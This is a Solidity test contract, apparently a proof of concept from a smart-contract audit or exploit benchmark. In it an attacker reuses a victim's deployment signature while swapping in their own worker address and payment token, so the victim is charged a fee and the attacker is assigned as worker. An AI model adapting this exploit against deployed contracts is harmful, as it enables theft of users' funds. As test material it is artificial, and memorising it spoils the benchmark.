// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);

        // Admin setup: enable payment token and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim normal setup: fund and approve the protocol payment token.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Register before any fee moves.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64proposal";
        string memory serverURL = "https://server";

        // Victim signs only projectId, proposal, and serverURL.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker substitutes privateWorkerAddress and tokenAddress.
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, attacker, serverURL, address(mockToken), sig
        );

        assertEq(mockToken.balanceOf(victim), beforeBal - 100e18, "victim did not pay substituted fee");
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker was not assigned as worker");
    }
}
